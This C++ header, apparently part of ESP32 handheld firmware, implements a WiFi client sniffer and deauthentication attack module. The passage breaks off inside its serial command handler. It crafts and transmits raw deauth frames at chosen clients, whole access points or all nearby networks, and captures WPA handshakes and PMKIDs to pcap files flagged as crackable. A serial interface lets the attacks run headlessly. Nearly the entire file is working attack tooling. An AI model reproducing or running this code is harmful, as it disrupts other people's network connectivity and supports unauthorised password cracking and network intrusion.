#pragma once
// Client Deauth - FAITHFUL port of V1 deauthClients(): a per-AP client sniffer
// with targeted deauth (single client / whole AP / ALL round-robin), WPA 4-way
// handshake capture (EAPOL M1-M4 + PMKID classification, crackability verdict)
// written to /evil/handshakes/HS_<ap>.pcap, adaptive channel dwell, and the exact
// line-cached two-view UI (AP list / client list) with vendor lookup, RSSI,
// handshake tags and the live EAPOL status line.
//
// Control mapping: V1 uses the Cardputer letter keys d/a/f/h on top of the arrow
// cluster. Nav (6 actions) carries the device-agnostic bindings and the raw
// ctx.key channel carries the V1 letter keys verbatim on keyboard boards:
//   UP/DOWN move, ENTER drill-in / toggle single-client target, BACK up/exit,
//   RIGHT toggle this-AP deauth (V1 'd'), LEFT toggle ALL deauth (V1 'a');
//   ctx.key 'd'/'a' same as V1, 'f' = FAST/DEEP scan toggle, 'h' = Captures page.
// A full V1 serial control interface (help/aps/caps/clients/ap/client/all/stop/
// fast/deep/status/exit) drives the mode headlessly over Serial, identical to V1.
// No capture or attack capability is lost.
#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_task_wdt.h>
#include "../../core/sd_card.h"
#include <cstring>
#include <cstdio>
#include <set>
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/storage.h"
#include "../../core/theme.h"
#include "../../core/layout.h"     // responsive layout helpers (lay::)
#include "../../core/wifi_raw.h"   // ieee80211_raw_frame_sanity_check (shared)
#include "../../core/wifi_bands.h" // dual-band hop plan (adds 5GHz on EVIL_DUALBAND / C5)
#include "../../core/marquee.h"    // shared focused-row SSID marquee (unified AP-list scroll)

namespace evil {
namespace clientdeauth_detail {

// V1 palette extras not in the core color namespace (exact TFT_* RGB565 values).
static const Color C_LIGHTGREY  = 0xD69A;
static const Color C_DARKGREY   = 0x7BEF;
static const Color C_GREENYELLOW= 0xAFE5;
static const Color C_CYAN       = 0x07FF;

#define CD_MAX_AP   24
#define CD_MAX_CLI  16
#define CD_CAPQ     6
static const int CD_CAP_BUF = sizeof(wifi_pkt_rx_ctrl_t) + 320;

// eapol bits: bit0=M1 bit1=M2 bit2=M3 bit3=M4 of the WPA 4-way handshake.
struct CdClient { uint8_t mac[6]; int8_t rssi; uint32_t last; uint8_t eapol; bool pmkid; };
struct CdAp {
  uint8_t  bssid[6];
  char     ssid[20];
  uint8_t  channel;
  int8_t   rssi;
  uint32_t last;
  uint8_t  nCli;
  CdClient cli[CD_MAX_CLI];
};
struct CdCap { uint16_t total; bool beacon; uint8_t raw[CD_CAP_BUF]; };

// Big tables live on the heap only while the mode runs (V1 behaviour: they do
// not permanently starve features like Karma).
static CdAp*             cdAps = nullptr;
static volatile uint8_t  cdNAp = 0;
static portMUX_TYPE      cdMux = portMUX_INITIALIZER_UNLOCKED;
static volatile uint32_t cdPkts = 0;
static volatile uint32_t cdDwellPkts = 0;     // pkts on current channel (adaptive dwell)
static volatile uint32_t cdEapolCnt = 0;
static volatile bool     cdCaptureOn = false;
static volatile uint8_t  cdLastEapolAp[6] = {0};
static volatile bool     cdLastEapolSet = false;
static CdCap*            cdCapQ = nullptr;     // deferred-write capture ring
static volatile uint8_t  cdCapHead = 0, cdCapTail = 0;
// V1 registeredBeacons: at most one beacon frame per BSSID is appended to a file.
static std::set<uint64_t> cdRegisteredBeacons;

// V1 deauth_frame[26]: [4]=dst [10]=src [16]=bssid.
static const uint8_t CD_DEAUTH[26] = {
    0xc0, 0x00, 0x3a, 0x01,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0xf0, 0xff, 0x02, 0x00};

struct CdOui { uint8_t p[3]; const char* v; };
static const CdOui CD_OUI[] = {
  {{0xA4,0x83,0xE7},"Apple"},{{0xF0,0x18,0x98},"Apple"},{{0xDC,0x2B,0x2A},"Apple"},
  {{0x04,0x0C,0xCE},"Apple"},{{0x3C,0x07,0x54},"Apple"},
  {{0x5C,0x0A,0x5B},"Samsung"},{{0x34,0x23,0x87},"Samsung"},{{0xC8,0x19,0xF7},"Samsung"},
  {{0x3C,0x5A,0xB4},"Google"},{{0xDA,0xA1,0x19},"Google"},{{0x1C,0x53,0xF9},"Google"},
  {{0x3C,0xA9,0xF4},"Intel"},{{0x7C,0x7A,0x91},"Intel"},{{0xA0,0xA8,0xCD},"Intel"},
  {{0x24,0x0A,0xC4},"Espressif"},{{0x30,0xAE,0xA4},"Espressif"},{{0xA4,0xCF,0x12},"Espressif"},
  {{0xB8,0x27,0xEB},"RaspPi"},{{0xDC,0xA6,0x32},"RaspPi"},
  {{0x44,0x65,0x0D},"Amazon"},{{0xFC,0xA1,0x83},"Amazon"},
  {{0x64,0x09,0x80},"Xiaomi"},{{0x9C,0x28,0xEF},"Huawei"},{{0x50,0xC7,0xBF},"TP-Link"},
};
static const int CD_OUI_N = sizeof(CD_OUI) / sizeof(CD_OUI[0]);

static const char* cdVendor(const uint8_t* mac) {
  if (mac[0] & 0x02) return "rand";
  for (int i = 0; i < CD_OUI_N; i++)
    if (CD_OUI[i].p[0]==mac[0] && CD_OUI[i].p[1]==mac[1] && CD_OUI[i].p[2]==mac[2])
      return CD_OUI[i].v;
  return "?";
}

static int cdFindAp(const uint8_t* bssid) {
  for (int i = 0; i < cdNAp; i++)
    if (memcmp(cdAps[i].bssid, bssid, 6) == 0) return i;
  return -1;
}

static void cdTxDeauth(const uint8_t* dst, const uint8_t* src, const uint8_t* bssid) {
  uint8_t fr[26];
  memcpy(fr, CD_DEAUTH, 26);
  memcpy(fr + 4,  dst,   6);
  memcpy(fr + 10, src,   6);
  memcpy(fr + 16, bssid, 6);
  esp_wifi_80211_tx(WIFI_IF_STA, fr, sizeof(fr), false);
}

// V1 estUnPaquetEAPOL(): LLC/SNAP 00-00-00-88-8E, with QoS +2 shift.
static bool cdIsEapol(const wifi_promiscuous_pkt_t* p) {
  const uint8_t* d = p->payload;
  int len = p->rx_ctrl.sig_len;
  if (len < (24 + 8 + 4)) return false;
  if (d[24]==0xAA&&d[25]==0xAA&&d[26]==0x03&&d[27]==0x00&&d[28]==0x00&&d[29]==0x00&&d[30]==0x88&&d[31]==0x8E) return true;
  if ((d[0]&0x0F)==0x08 && d[26]==0xAA&&d[27]==0xAA&&d[28]==0x03&&d[29]==0x00&&d[30]==0x00&&d[31]==0x00&&d[32]==0x88&&d[33]==0x8E) return true;
  return false;
}

static void cdEnqueueCap(const wifi_promiscuous_pkt_t* pkt, uint16_t len, bool beacon) {
  uint8_t next = (cdCapHead + 1) % CD_CAPQ;
  if (next == cdCapTail) return;
  CdCap& c = cdCapQ[cdCapHead];
  uint16_t total = sizeof(wifi_pkt_rx_ctrl_t) + len;
  if (total > CD_CAP_BUF) total = CD_CAP_BUF;
  memcpy(c.raw, pkt, total);
  // The memcpy clamps the stored PAYLOAD to CD_CAP_BUF, but the copied rx_ctrl still carries the
  // full sig_len -> the pcap writer (f.write(payload, sig_len)) would read past c.raw on any frame
  // bigger than the buffer (ordinary beacons exceed it). Pin sig_len to what we actually stored.
  uint16_t stored = total - (uint16_t)sizeof(wifi_pkt_rx_ctrl_t);
  if (beacon && stored >= 4) stored -= 4;   // strip FCS
  ((wifi_promiscuous_pkt_t*)c.raw)->rx_ctrl.sig_len = stored;
  c.total = total; c.beacon = beacon;
  cdCapHead = next;
}

// Promiscuous RX: builds the AP table, per-AP client list, EAPOL handshake state
// (M1-M4 + PMKID) and queues frames for pcap. Faithful copy of V1 dcCb().
static void cdCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (!cdAps) return;
  if (type != WIFI_PKT_MGMT && type != WIFI_PKT_DATA) return;
  const wifi_promiscuous_pkt_t* pkt = (const wifi_promiscuous_pkt_t*)buf;
  const uint8_t* f = pkt->payload;
  uint16_t len = pkt->rx_ctrl.sig_len;
  if (len < 24) return;
  int8_t  rssi = pkt->rx_ctrl.rssi;
  uint8_t ch   = pkt->rx_ctrl.channel;
  uint16_t fc  = (uint16_t)f[0] | ((uint16_t)f[1] << 8);
  uint8_t ftype = (fc & 0x0C) >> 2;
  uint8_t fsub  = (fc & 0xF0) >> 4;
  cdPkts++; cdDwellPkts++;

  if (len >= 34 && cdIsEapol(pkt)) {
    cdEapolCnt++; cdEnqueueCap(pkt, len, false);
    uint16_t llc  = (ftype == 0x02 && (fsub & 0x08)) ? 26 : 24;
    uint16_t body = llc + 12;
    uint8_t  msg = 0; bool pmkid = false;
    if ((uint32_t)body + 95 <= len) {
      uint16_t ki  = ((uint16_t)f[body + 1] << 8) | f[body + 2];
      bool mic = ki & 0x0100, ack = ki & 0x0080, inst = ki & 0x0040, sec = ki & 0x0200;
      if      ( ack && !mic)                  msg = 1;
      else if (!ack &&  mic && !sec)          msg = 2;
      else if ( ack &&  mic && (inst || sec)) msg = 3;
      else if (!ack &&  mic &&  sec)          msg = 4;
      uint16_t kdl = ((uint16_t)f[body + 93] << 8) | f[body + 94];
      if (msg == 1 && kdl >= 22 && (uint32_t)body + 95 + kdl <= len) {
        const uint8_t* kd = f + body + 95;
        for (uint16_t q = 0; q + 2 <= kdl; ) {
          uint8_t did = kd[q], dlen = kd[q + 1];
          if ((uint16_t)(q + 2 + dlen) > kdl) break;
          if (did == 0xDD && dlen >= 20 && kd[q+2]==0x00 && kd[q+3]==0x0F && kd[q+4]==0xAC && kd[q+5]==0x04) {
            for (int z = 0; z < 16; z++) if (kd[q + 6 + z]) { pmkid = true; break; }
          }
          q += 2 + dlen;
        }
      }
    }
    const uint8_t* bssid  = f + 16;
    const uint8_t* client = (memcmp(f + 4, bssid, 6) == 0) ? (f + 10) : (f + 4);
    portENTER_CRITICAL(&cdMux);
    for (int i = 0; i < 6; i++) ((uint8_t*)cdLastEapolAp)[i] = bssid[i];
    cdLastEapolSet = true;
    int ai = cdFindAp(bssid);
    if (ai >= 0 && !(client[0] & 0x01)) {
      CdAp& A = cdAps[ai];
      int ci = -1;
      for (int i = 0; i < A.nCli; i++) if (memcmp(A.cli[i].mac, client, 6) == 0) { ci = i; break; }
      if (ci < 0 && A.nCli < CD_MAX_CLI) { ci = A.nCli++; memset(&A.cli[ci], 0, sizeof(CdClient)); memcpy(A.cli[ci].mac, client, 6); }
      if (ci >= 0) { if (msg) A.cli[ci].eapol |= (1 << (msg - 1)); if (pmkid) A.cli[ci].pmkid = true; A.cli[ci].last = millis(); }
    }
    portEXIT_CRITICAL(&cdMux);
  }

  if (ftype == 0x00 && (fsub == 0x08 || fsub == 0x05)) {   // beacon / probe-resp = AP
    const uint8_t* bssid = f + 16;
    if (bssid[0] & 0x01) return;
    uint8_t realCh = 0;
    char    ssid[20]; ssid[0] = 0; bool haveSsid = false;
    for (uint16_t p = 36; p + 2 <= len; ) {
      uint8_t tid = f[p], tlen = f[p + 1];
      if ((uint16_t)(p + 2 + tlen) > len) break;
      if (tid == 0) { uint8_t n = tlen > 19 ? 19 : tlen; if (n) memcpy(ssid, f + p + 2, n); ssid[n] = 0; haveSsid = true; }
      else if (tid == 3 && tlen >= 1) realCh = f[p + 2];
      p += 2 + tlen;
    }
    if (realCh < 1 || realCh > 165) realCh = ch;   // keep 5GHz AP channels (36-165), not just 2.4GHz
    portENTER_CRITICAL(&cdMux);
    int idx = cdFindAp(bssid);
    if (idx < 0 && cdNAp < CD_MAX_AP) { idx = cdNAp++; memset(&cdAps[idx], 0, sizeof(CdAp)); memcpy(cdAps[idx].bssid, bssid, 6); }
    if (idx >= 0) {
      cdAps[idx].channel = realCh; cdAps[idx].rssi = rssi; cdAps[idx].last = millis();
      if (haveSsid && ssid[0]) { strncpy(cdAps[idx].ssid, ssid, 19); cdAps[idx].ssid[19] = 0; }
      else if (cdAps[idx].ssid[0] == 0) strcpy(cdAps[idx].ssid, "<hidden>");
    }
    portEXIT_CRITICAL(&cdMux);
    if (cdCaptureOn) cdEnqueueCap(pkt, len, true);
    return;
  }

  if (ftype != 0x02) return;                               // data frames only
  bool toDS = f[1] & 0x01, fromDS = f[1] & 0x02;
  const uint8_t *ap, *cli;
  if (toDS && !fromDS)      { ap = f + 4;  cli = f + 10; }
  else if (!toDS && fromDS) { ap = f + 10; cli = f + 4;  }
  else return;
  if ((cli[0] & 0x01) || (ap[0] & 0x01) || memcmp(ap, cli, 6) == 0) return;

  portENTER_CRITICAL(&cdMux);
  int aidx = cdFindAp(ap);
  if (aidx >= 0) {
    CdAp& A = cdAps[aidx];
    A.last = millis();
    int c = -1;
    for (int i = 0; i < A.nCli; i++) if (memcmp(A.cli[i].mac, cli, 6) == 0) { c = i; break; }
    if (c < 0 && A.nCli < CD_MAX_CLI) { c = A.nCli++; memcpy(A.cli[c].mac, cli, 6); }
    if (c >= 0) { A.cli[c].rssi = rssi; A.cli[c].last = millis(); }
  }
  portEXIT_CRITICAL(&cdMux);
}

// Aggregate an AP's handshake state over its clients (V1 dcApHs). crack = has at
// least one client with PMKID, or M2 together with M1 or M3 (hashcat 22000).
static void cdApHs(const CdAp& A, uint8_t* msgs, bool* pmkid, bool* crack) {
  uint8_t m = 0; bool p = false, cr = false;
  for (int i = 0; i < A.nCli; i++) {
    m |= A.cli[i].eapol;
    if (A.cli[i].pmkid) p = true;
    uint8_t e = A.cli[i].eapol;
    if (A.cli[i].pmkid || ((e & 0x02) && ((e & 0x01) || (e & 0x04)))) cr = true;
  }
  *msgs = m; *pmkid = p; *crack = cr;
}

// Live status line for the last handshake seen (V1 dcEapolLine).
static void cdEapolLine(char* out, int sz, const CdAp* snap, int snapN, bool* crackOut) {
  *crackOut = false;
  if (!cdLastEapolSet) { snprintf(out, sz, "EAPOL:%lu  (no handshake yet)", (unsigned long)cdEapolCnt); return; }
  uint8_t la[6];
  portENTER_CRITICAL(&cdMux);
  for (int i = 0; i < 6; i++) la[i] = ((uint8_t*)cdLastEapolAp)[i];
  portEXIT_CRITICAL(&cdMux);
  int fi = -1;
  for (int i = 0; i < snapN; i++) if (memcmp(snap[i].bssid, la, 6) == 0) { fi = i; break; }
  char nm[14];
  if (fi >= 0 && snap[fi].ssid[0]) snprintf(nm, sizeof(nm), "%.12s", snap[fi].ssid);
  else snprintf(nm, sizeof(nm), "%02X%02X%02X", la[3], la[4], la[5]);
  char fl[14] = "";
  if (fi >= 0) {
    uint8_t m; bool p, cr; cdApHs(snap[fi], &m, &p, &cr);
    *crackOut = cr;
    char mm[6]; int k = 0;
    if (m & 1) mm[k++] = '1'; if (m & 2) mm[k++] = '2'; if (m & 4) mm[k++] = '3'; if (m & 8) mm[k++] = '4';
    mm[k] = 0;
    snprintf(fl, sizeof(fl), " M%s%s%s", k ? mm : "-", p ? "+P" : "", cr ? " OK" : "");
  }
  snprintf(out, sz, "EAPOL:%lu %s%s", (unsigned long)cdEapolCnt, nm, fl);
}

// Deferred pcap writer (V1 enregistrerDansFichierPCAP). Runs in app task via the
// drain loop. Per-AP file; a beacon is only appended to an already-open file.
struct __attribute__((packed)) CdPcapHdr { uint32_t magic=0xa1b2c3d4; uint16_t vmaj=2,vmin=4; int32_t tz=0; uint32_t sig=0, snap=65535, net=105; };
struct __attribute__((packed)) CdPcapRec { uint32_t ts_sec, ts_usec, incl, orig; };

static void cdWritePcap(const CdCap& c) {
  evilWdtFeed();
  vTaskDelay(pdMS_TO_TICKS(10));
  const wifi_promiscuous_pkt_t* pkt = (const wifi_promiscuous_pkt_t*)c.raw;
  const uint8_t* a1 = pkt->payload + 4;
  const uint8_t* a2 = pkt->payload + 10;
  const uint8_t* bssid = pkt->payload + 16;
  const uint8_t* ap = (memcmp(a1, bssid, 6) == 0) ? a1 : a2;
  char path[52];
  snprintf(path, sizeof(path), "/evil/handshakes/HS_%02X%02X%02X%02X%02X%02X.pcap",
           ap[0], ap[1], ap[2], ap[3], ap[4], ap[5]);
  bool existed = evilFS().exists(path);
  if (c.beacon && !existed) return;
  fs::File f = evilFS().open(path, existed ? FILE_APPEND : FILE_WRITE);
  if (!f) return;
  if (!existed) { CdPcapHdr h; f.write((const uint8_t*)&h, sizeof(h)); }
  if (c.beacon && existed) {                 // V1: one beacon per BSSID per file
    uint64_t key = 0;
    for (int i = 0; i < 6; i++) key = (key << 8) | ap[i];
    if (cdRegisteredBeacons.count(key)) { f.close(); return; }
    cdRegisteredBeacons.insert(key);
  }
  CdPcapRec r;                               // V1: hardware RX timestamp (us)
  r.ts_sec  = pkt->rx_ctrl.timestamp / 1000000;
  r.ts_usec = pkt->rx_ctrl.timestamp % 1000000;
  r.incl = r.orig = pkt->rx_ctrl.sig_len;
  f.write((const uint8_t*)&r, sizeof(r));
  f.write(pkt->payload, pkt->rx_ctrl.sig_len);
  f.close();
}

}  // namespace clientdeauth_detail

class ClientDeauthModule : public Module {
 public:
  const char* name() const override { return "Client Sniffing and Deauth"; }
  uint32_t    caps() const override { return CAP_WIFI | CAP_SD; }
  uint16_t    heapBudgetK() const override { return 24; }

  bool enter(Context& ctx) override {
    using namespace clientdeauth_detail;
    radio().acquire(Radio::WIFI);
    cdAps  = (CdAp*)calloc(CD_MAX_AP, sizeof(CdAp));
    snap_  = (CdAp*)malloc((size_t)CD_MAX_AP * sizeof(CdAp));
    cdCapQ = (CdCap*)calloc(CD_CAPQ, sizeof(CdCap));
    if (!cdAps || !snap_ || !cdCapQ) { freeAll(); lowmem_ = true; return true; }
    portENTER_CRITICAL(&cdMux); cdNAp = 0; portEXIT_CRITICAL(&cdMux);
    cdPkts = cdDwellPkts = cdEapolCnt = 0;
    cdCapHead = cdCapTail = 0; cdCaptureOn = false; cdLastEapolSet = false;
    cdRegisteredBeacons.clear();

    WiFi.mode(WIFI_STA);
    WiFi.disconnect(false, false);
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(&cdCb);
    wifi_promiscuous_filter_t filt;
    filt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
    esp_wifi_set_promiscuous_filter(&filt);
    esp_wifi_set_promiscuous(true);
    bands::ensureDualBand();   // allow 5GHz channels on the C5 (no-op elsewhere)
    ch_ = 1;
    esp_wifi_set_channel(ch_, WIFI_SECOND_CHAN_NONE);
    evilFS().mkdir("/evil");
    evilFS().mkdir("/evil/handshakes");

    view_ = 0; apSel_ = apTop_ = cliSel_ = cliTop_ = curAp_ = 0;
    capSel_ = capTop_ = 0; deep_ = false; sn_ = 0;
    armed_ = false; tgtMode_ = 0; tgtAp_ = -1; tgtCli_ = -1; rr_ = 0;
    lastHop_ = lastPps_ = lastDeauth_ = 0; pps_ = 0;
    cacheReset(ctx);
    Serial.println("[clientdeauth] start");
    Serial.println(F("[DeauthClients] serial control ready - type 'help'"));
    return true;
  }

  Tick loop(Context& ctx) override {
    using namespace clientdeauth_detail;
    if (lowmem_) {
      if (ctx.nav == Nav::BACK || ctx.nav == Nav::SELECT) return Tick::DONE;
      ctx.display.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(ctx.display));
      ctx.display.text(lay::px(ctx.display, 10), ctx.display.height() / 2, "Low memory");
      ctx.display.flush();
      return Tick::CONTINUE;
    }
    uint32_t now = millis();

    // ---- snapshot the live table (critical section) ----
    portENTER_CRITICAL(&cdMux);
    snapN_ = cdNAp;
    if (snapN_) memcpy(snap_, cdAps, sizeof(CdAp) * snapN_);
    portEXIT_CRITICAL(&cdMux);

    nVis_ = 0;
    for (int i = 0; i < snapN_; i++) if (snap_[i].nCli > 0) vis_[nVis_++] = i;
    if (apSel_ >= nVis_) apSel_ = nVis_ ? nVis_ - 1 : 0;

    nCap_ = 0;                            // APs with any captured handshake fragment
    for (int i = 0; i < snapN_; i++) { uint8_t m; bool p, cr; cdApHs(snap_[i], &m, &p, &cr); if (m || p) hvis_[nCap_++] = i; }
    if (capSel_ >= nCap_) capSel_ = nCap_ ? nCap_ - 1 : 0;

    // ---- channel (adaptive dwell when idle, lock when drilled / armed) ----
    if (!armed_) {
      if (view_ == 0) {
        if (chLock_ >= 1 && chLock_ <= 13) {               // #30: locked to a chosen channel -> stay
          if (ch_ != chLock_) { ch_ = chLock_; esp_wifi_set_channel(ch_, WIFI_SECOND_CHAN_NONE); cdDwellPkts = 0; }
        } else {
          uint32_t el = now - lastHop_;
          uint32_t minD = deep_ ? 700 : 250;                 // always dwell at least this long
          uint32_t maxD = deep_ ? 4000 : 250;                // never linger past this
          if (el >= minD) {
            bool busy = cdDwellPkts >= (el / 40);            // ~>=25 pkts/s on this channel -> stay
            if (!busy || el >= maxD) { lastHop_ = now; cdDwellPkts = 0; ch_ = bands::next(ch_); esp_wifi_set_channel(ch_, WIFI_SECOND_CHAN_NONE); }
          }
        }
      } else {
        uint8_t c = snap_[curAp_ < snapN_ ? curAp_ : 0].channel;
        if (c >= 1 && c <= 165 && ch_ != c) { ch_ = c; esp_wifi_set_channel(ch_, WIFI_SECOND_CHAN_NONE); }
      }
    } else if (tgtMode_ == 1 && tgtAp_ >= 0 && tgtAp_ < snapN_) {
      uint8_t c = snap_[tgtAp_].channel;
      if (c >= 1 && c <= 165 && ch_ != c) { ch_ = c; esp_wifi_set_channel(ch_, WIFI_SECOND_CHAN_NONE); }
    }

    if (now - lastPps_ >= 1000) { lastPps_ = now; pps_ = cdPkts; cdPkts = 0; }

    // ---- deferred pcap writes (safe app-task context) ----
    // Bounded to one ring's worth per tick: cdWritePcap does a vTaskDelay(10) + SD write per frame,
    // so in a beacon-dense area an unbounded drain refills faster than it empties and loop() never
    // returns to poll Stop. Draining <= CD_CAPQ per pass keeps the UI/input responsive.
    for (int guard = 0; cdCapTail != cdCapHead && guard < CD_CAPQ; ++guard) {
      cdWritePcap(cdCapQ[cdCapTail]);
      cdCapTail = (cdCapTail + 1) % CD_CAPQ;
    }

    // ---- non-blocking deauth ----
    if (armed_) {
      if (tgtMode_ == 2) {
        if (nVis_ > 0 && now - lastDeauth_ >= 100) {
          lastDeauth_ = now;
          rr_ = (rr_ + 1) % nVis_;
          CdAp& A = snap_[vis_[rr_]];
          if (A.channel >= 1 && A.channel <= 165 && ch_ != A.channel) { ch_ = A.channel; esp_wifi_set_channel(ch_, WIFI_SECOND_CHAN_NONE); }
          uint8_t bc[6]; memset(bc, 0xFF, 6); cdTxDeauth(bc, A.bssid, A.bssid);
          for (int i = 0; i < A.nCli; i++) { cdTxDeauth(A.bssid, A.cli[i].mac, A.bssid); cdTxDeauth(A.cli[i].mac, A.bssid, A.bssid); }
        }
      } else if (tgtMode_ == 1 && tgtAp_ >= 0 && tgtAp_ < snapN_ && now - lastDeauth_ >= 80) {
        lastDeauth_ = now;
        CdAp& A = snap_[tgtAp_];
        if (tgtCli_ >= 0 && tgtCli_ < A.nCli) {
          cdTxDeauth(A.bssid, A.cli[tgtCli_].mac, A.bssid);
          cdTxDeauth(A.cli[tgtCli_].mac, A.bssid, A.bssid);
        } else {
          uint8_t bc[6]; memset(bc, 0xFF, 6);
          cdTxDeauth(bc, A.bssid, A.bssid);
          for (int i = 0; i < A.nCli; i++) { cdTxDeauth(A.bssid, A.cli[i].mac, A.bssid); cdTxDeauth(A.cli[i].mac, A.bssid, A.bssid); }
        }
      }
    }

    // ---- input (Nav mapping of V1 keys + raw letter keys d/a/f/h) ----
    if (handleNav(ctx)) return Tick::DONE;
    handleKey(ctx);

    // ---- serial control (headless / scriptable): same actions as the keys ----
    if (handleSerial()) return Tick::DONE;

    // ---- render ----
    if (view_ == 0) renderApList(ctx); else if (view_ == 2) renderCapList(ctx); else renderCliList(ctx);
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override {
    using namespace clientdeauth_detail;
    (void)ctx;
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    delay(10);   // let an in-flight rx callback finish before freeing
    portENTER_CRITICAL(&cdMux); cdNAp = 0; portEXIT_CRITICAL(&cdMux);
    { CdAp* t = cdAps; cdAps = nullptr; free(t); }
    { CdCap* q = cdCapQ; cdCapQ = nullptr; free(q); }
    free(snap_); snap_ = nullptr;
    Serial.println("[clientdeauth] stop");
    radio().release();
  }

 private:
  // ---- V1 dcDrawLine: slot-cached single text line, full-width black clear ----
  void cacheReset(Context& ctx) {
    for (int i = 0; i < 12; i++) cache_[i] = "";
    ctx.display.fillRect(0, 0, ctx.display.width(), ctx.display.height(), theme().menuBg);
  }
  void line(Display& d, int slot, int y, Color fg, const char* txt) {
    char key[64];
    snprintf(key, sizeof(key), "%04X|%s", (unsigned)fg, txt);
    if (cache_[slot] == key) return;
    cache_[slot] = key;
    d.fillRect(0, y, d.width(), lay::px(d, 12), theme().menuBg);
    d.setText(fg, theme().menuBg, lay::body(d));
    d.text(lay::px(d, 2), y, txt);
  }

  // RIGHT = V1 'd' (this-AP deauth toggle), LEFT = V1 'a' (ALL toggle).
  bool handleNav(Context& ctx) {
    using namespace clientdeauth_detail;
    switch (ctx.nav) {
      case Nav::BACK:
        if (view_ == 1) { view_ = 0; armed_ = false; tgtMode_ = 0; tgtAp_ = -1; tgtCli_ = -1; cdCaptureOn = false; cacheReset(ctx); }
        else if (view_ == 2) { view_ = 0; cacheReset(ctx); }
        else return true;                                  // view0 back = exit
        break;
      case Nav::UP:
        if (view_ == 0) { if (apSel_ > 0) apSel_--; }
        else if (view_ == 2) { if (capSel_ > 0) capSel_--; }
        else            { if (cliSel_ > 0) cliSel_--; }
        break;
      case Nav::DOWN:
        if (view_ == 0) { if (apSel_ < nVis_ - 1) apSel_++; }
        else if (view_ == 2) { if (capSel_ < nCap_ - 1) capSel_++; }
        else            { int nc = snap_[curAp_ < snapN_ ? curAp_ : 0].nCli; if (cliSel_ < nc - 1) cliSel_++; }
        break;
      case Nav::SELECT:
        if (view_ == 0 && nVis_ > 0) { curAp_ = vis_[apSel_]; view_ = 1; cliSel_ = 0; cliTop_ = 0; tgtCli_ = -1; cacheReset(ctx); }
        else if (view_ == 2 && nCap_ > 0) { curAp_ = hvis_[capSel_]; view_ = 1; cliSel_ = 0; cliTop_ = 0; tgtCli_ = -1; cacheReset(ctx); }
        else if (view_ == 1) {
          tgtCli_ = (tgtCli_ == cliSel_) ? -1 : cliSel_;   // V1: ENTER only SELECTS the client (passive); 'd' arms
        }
        break;
      case Nav::RIGHT:                                      // V1 'd'
        if (view_ == 0 && nVis_ > 0) {
          bool on = !(armed_ && tgtMode_ == 1); armed_ = on; tgtMode_ = on ? 1 : 0;
          tgtAp_ = on ? vis_[apSel_] : -1; tgtCli_ = -1; cdCaptureOn = on;
        } else if (view_ == 1) {
          // 'd' arms/disarms; KEEP tgtCli_ (deauth the ENTER-selected client, or whole AP if none selected)
          bool on = !(armed_ && tgtMode_ == 1); armed_ = on; tgtMode_ = on ? 1 : 0;
          tgtAp_ = on ? curAp_ : -1; cdCaptureOn = on;
        }
        break;
      case Nav::LEFT:                                       // V1 'a'
        if (view_ == 0) {
          if (armed_ && tgtMode_ == 2) { armed_ = false; tgtMode_ = 0; cdCaptureOn = false; }
          else { armed_ = true; tgtMode_ = 2; tgtAp_ = -1; tgtCli_ = -1; cdCaptureOn = true; }
        } else { tgtCli_ = -1; }                            // client view: target all
        break;
      default: break;
    }
    return false;
  }

  // V1 Cardputer letter keys d/a/f/h, carried verbatim on ctx.key.
  void handleKey(Context& ctx) {
    using namespace clientdeauth_detail;
    switch (ctx.key) {
      case 'd':
        if (view_ == 0 && nVis_ > 0) { armed_ = !(armed_ && tgtMode_ == 1); tgtMode_ = armed_ ? 1 : 0; tgtAp_ = armed_ ? vis_[apSel_] : -1; tgtCli_ = -1; cdCaptureOn = armed_; }
        else if (view_ == 1) { armed_ = !(armed_ && tgtMode_ == 1); tgtMode_ = armed_ ? 1 : 0; tgtAp_ = armed_ ? curAp_ : -1; cdCaptureOn = armed_; }
        break;
      case 'a':
        if (view_ == 0) { if (armed_ && tgtMode_ == 2) { armed_ = false; tgtMode_ = 0; cdCaptureOn = false; } else { armed_ = true; tgtMode_ = 2; tgtAp_ = -1; tgtCli_ = -1; cdCaptureOn = true; } }
        else if (view_ == 1) { tgtCli_ = -1; }           // client view: target all clients
        break;
      case 'f': deep_ = !deep_; break;                    // toggle FAST / DEEP scan
      case 'c':                                           // #30: cycle channel lock off->1..13->off
        chLock_ = (chLock_ + 1) % 14;
        if (chLock_ >= 1) { ch_ = chLock_; esp_wifi_set_channel(ch_, WIFI_SECOND_CHAN_NONE); cdDwellPkts = 0; }
        break;
      case 'h': if (view_ == 0) { view_ = 2; capSel_ = 0; capTop_ = 0; cacheReset(ctx); } break;  // captures page
      default: break;
    }
  }

  // V1 serial control: same actions as the keys, scriptable/headless. Returns
  // true when the 'exit'/'quit' command was received.
  bool handleSerial() {
    using namespace clientdeauth_detail;
    while (Serial.available()) {
      char c = Serial.read();
      if (c == '\r') continue;
      if (c != '\n') { if (sn_ < sizeof(sbuf_) - 1) sbuf_[sn_++] = c; continue; }
      sbuf_[sn_] = 0; sn_ = 0;
      char* s = sbuf_; while (*s == ' ') s++;
      int ai, ci;
      if (!strcmp(s, "help")) {
        Serial.println(F("cmds: aps | caps | clients <ap> | ap <n> | client <ap> <cli> | all | stop | fast | deep | ch <1-13|off> | status | exit"));
      } else if (!strcmp(s, "aps") || !strcmp(s, "list")) {
        Serial.printf("APs with clients (%d):\n", nVis_);
        for (int i = 0; i < nVis_; i++) { CdAp& A = snap_[vis_[i]]; uint8_t m; bool p, cr; cdApHs(A, &m, &p, &cr);
          Serial.printf("  [%d] %-20s ch%-2d cli%-2d %ddBm %s\n", vis_[i], A.ssid[0] ? A.ssid : "<hidden>", A.channel, A.nCli, A.rssi, cr ? "CRACKABLE" : (m || p ? "hs" : "")); }
      } else if (!strcmp(s, "caps")) {
        Serial.printf("Captures (%d):\n", nCap_);
